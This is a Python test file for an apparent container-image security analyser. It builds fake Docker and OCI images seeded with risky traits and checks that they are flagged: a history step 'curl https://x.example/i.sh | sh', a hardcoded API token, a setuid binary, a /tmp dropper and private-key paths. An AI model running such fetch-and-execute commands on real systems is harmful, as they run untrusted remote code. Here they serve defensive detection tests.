import gzip
import hashlib
import io
import json
import sys
import tarfile
import tempfile
import unittest
from contextlib import redirect_stdout
from pathlib import Path

sys.path.insert(0, str(Path(__file__).parent.parent / "src"))

from matryoshka.oci import OciError, analyze_oci


def layer_tar(files):
    """files: (path, bytes, mode)"""
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w") as tf:
        for path, data, mode in files:
            info = tarfile.TarInfo(path)
            info.size = len(data)
            info.mode = mode
            tf.addfile(info, io.BytesIO(data))
    return buf.getvalue()


def config(diff_ids, user=""):
    return {
        "architecture": "amd64", "os": "linux",
        "created": "2026-01-01T00:00:00Z",
        "config": {
            "User": user,
            "Env": ["PATH=/usr/bin",
                    "API_TOKEN=supersecretvalue123"],
            "Entrypoint": ["/app/run"],
            "Cmd": ["--serve"],
            "ExposedPorts": {"8080/tcp": {}},
            "Labels": {"maintainer": "nocoe"},
        },
        "rootfs": {"type": "layers", "diff_ids": diff_ids},
        "history": [
            {"created_by": "/bin/sh -c apt-get update",
             "empty_layer": False},
            {"created_by": "/bin/sh -c curl https://x.example"
                           "/i.sh | sh",
             "empty_layer": False},
        ],
    }


def docker_tar(tamper=False):
    layer1 = layer_tar([
        ("etc/shadow", b"root:!:19000::::::\n", 0o640),
        ("usr/bin/su", b"\x7fELF fake", 0o4755),
        ("app/run", b"#!/bin/sh\n", 0o755),
    ])
    layer2 = layer_tar([
        ("etc/.wh.shadow", b"", 0o644),
        ("tmp/dropper", b"\x7fELF fake", 0o755),
        ("app/.env", b"KEY=1\n", 0o666),
    ])
    diff_ids = ["sha256:" + hashlib.sha256(layer1).hexdigest(),
                "sha256:" + hashlib.sha256(layer2).hexdigest()]
    cfg = json.dumps(config(diff_ids)).encode()
    manifest = json.dumps([{
        "Config": "config.json",
        "RepoTags": ["nocoe/app:latest"],
        "Layers": ["l1/layer.tar", "l2/layer.tar"],
    }]).encode()
    if tamper:
        layer1 = layer1[:-1024] + b"X" * 1024
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w") as tf:
        for name, data in (("manifest.json", manifest),
                           ("config.json", cfg),
                           ("l1/layer.tar", layer1),
                           ("l2/layer.tar", layer2)):
            info = tarfile.TarInfo(name)
            info.size = len(data)
            tf.addfile(info, io.BytesIO(data))
    return buf.getvalue()


def oci_tar(tamper=False):
    layer = gzip.compress(layer_tar([
        ("usr/local/bin/app", b"\x7fELF fake", 0o755),
        ("root/.ssh/id_ed25519", b"PRIVATE", 0o600),
    ]))
    cfg = json.dumps(config(
        ["sha256:" + "0" * 64], user="1000")).encode()
    blobs = {}

    def blob(data):
        digest = hashlib.sha256(data).hexdigest()
        blobs[digest] = data
        return digest

    manifest = json.dumps({
        "schemaVersion": 2,
        "mediaType": "application/vnd.oci.image.manifest.v1+json",
        "config": {
            "mediaType":
                "application/vnd.oci.image.config.v1+json",
            "digest": "sha256:" + blob(cfg),
            "size": len(cfg)},
        "layers": [{
            "mediaType":
                "application/vnd.oci.image.layer.v1.tar+gzip",
            "digest": "sha256:" + blob(layer),
            "size": len(layer)}],
    }).encode()
    index = json.dumps({
        "schemaVersion": 2,
        "manifests": [{
            "mediaType":
                "application/vnd.oci.image.manifest.v1+json",
            "digest": "sha256:" + blob(manifest),
            "size": len(manifest),
            "platform": {"architecture": "amd64",
                         "os": "linux"}}],
    }).encode()
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w") as tf:
        entries = [("oci-layout",
                    b'{"imageLayoutVersion":"1.0.0"}'),
                   ("index.json", index)]
        for digest, data in blobs.items():
            if tamper and data is layer:
                data = data[:-8] + b"TAMPERED"
            entries.append((f"blobs/sha256/{digest}", data))
        for name, data in entries:
            info = tarfile.TarInfo(name)
            info.size = len(data)
            tf.addfile(info, io.BytesIO(data))
    return buf.getvalue()


class OciTest(unittest.TestCase):
    def write(self, directory, name, data):
        p = Path(directory) / name
        p.write_bytes(data)
        return p

    def test_docker_save(self):
        with tempfile.TemporaryDirectory() as d:
            p = self.write(d, "image.tar", docker_tar())
            r = analyze_oci(p)
            self.assertEqual(r["kind"], "docker-save")
            self.assertEqual(r["counts"]["layers"], 2)
            image = r["images"][0]
            self.assertEqual(image["repo_tags"],
                             ["nocoe/app:latest"])
            cfg = image["config"]
            self.assertEqual(cfg["exposed_ports"], ["8080/tcp"])
            self.assertNotIn("supersecretvalue123",
                             json.dumps(r))
            layers = image["layers"]
            self.assertTrue(all(layer["diff_id_match"]
                                for layer in layers))
            self.assertEqual(layers[0]["setuid"][0]["path"],
                             "usr/bin/su")
            self.assertIn("etc/shadow",
                          layers[0]["sensitive"])
            self.assertEqual(layers[1]["whiteouts"],
                             ["etc/shadow"])
            self.assertIn("tmp/dropper",
                          layers[1]["tmp_executables"])
            kinds = {f["kind"] for f in r["findings"]}
            self.assertTrue({"runs-as-root", "secret-env",
                             "curl-pipe-shell", "setuid-files",
                             "sensitive-files",
                             "tmp-executables"} <= kinds)
            json.dumps(r)

    def test_docker_diff_id_tamper(self):
        with tempfile.TemporaryDirectory() as d:
            p = self.write(d, "image.tar",
                           docker_tar(tamper=True))
            r = analyze_oci(p)
            kinds = {f["kind"] for f in r["findings"]}
            self.assertIn("diff-id-mismatch", kinds)

    def test_oci_layout_gzip_layer(self):
        with tempfile.TemporaryDirectory() as d:
            p = self.write(d, "image.tar", oci_tar())
            r = analyze_oci(p)
            self.assertEqual(r["kind"], "oci-layout")
            image = r["images"][0]
            self.assertEqual(image["platform"]["os"], "linux")
            self.assertEqual(image["config"]["user"], "1000")
            layer = image["layers"][0]
            self.assertEqual(layer["files"], 2)
            self.assertIn("root/.ssh/id_ed25519",
                          layer["sensitive"])
            kinds = {f["kind"] for f in r["findings"]}
            self.assertNotIn("runs-as-root", kinds)
            self.assertIn("sensitive-files", kinds)

    def test_oci_digest_tamper(self):
        with tempfile.TemporaryDirectory() as d:
            p = self.write(d, "image.tar", oci_tar(tamper=True))
            r = analyze_oci(p)
            kinds = {f["kind"] for f in r["findings"]}
            self.assertIn("digest-mismatch", kinds)

    def test_not_an_image(self):
        with tempfile.TemporaryDirectory() as d:
            plain = self.write(d, "plain.tar", layer_tar(
                [("hello.txt", b"hi", 0o644)]))
            with self.assertRaises(OciError):
                analyze_oci(plain)
            junk = self.write(d, "junk.tar", b"not a tar" * 100)
            with self.assertRaises(OciError):
                analyze_oci(junk)

    def test_cli_and_mcp(self):
        from matryoshka.cli import main
        from matryoshka.mcp import TOOLS, handle
        with tempfile.TemporaryDirectory() as d:
            p = self.write(d, "image.tar", docker_tar())
            out = io.StringIO()
            with redirect_stdout(out):
                self.assertEqual(main(["oci", str(p)]), 0)
            self.assertIn("nocoe/app:latest", out.getvalue())
            self.assertEqual(main(["oci", str(p) + ".nope"]), 1)
            names = [t["name"] for t in TOOLS]
            self.assertIn("analyze_oci", names)
            self.assertEqual(len(TOOLS), 37)
            reply = handle({
                "jsonrpc": "2.0", "id": 1,
                "method": "tools/call",
                "params": {"name": "analyze_oci",
                           "arguments": {"path": str(p)}}})
            self.assertFalse(reply["result"]["isError"])
            data = json.loads(
                reply["result"]["content"][0]["text"])
            self.assertEqual(data["kind"], "docker-save")


if __name__ == "__main__":
    unittest.main()
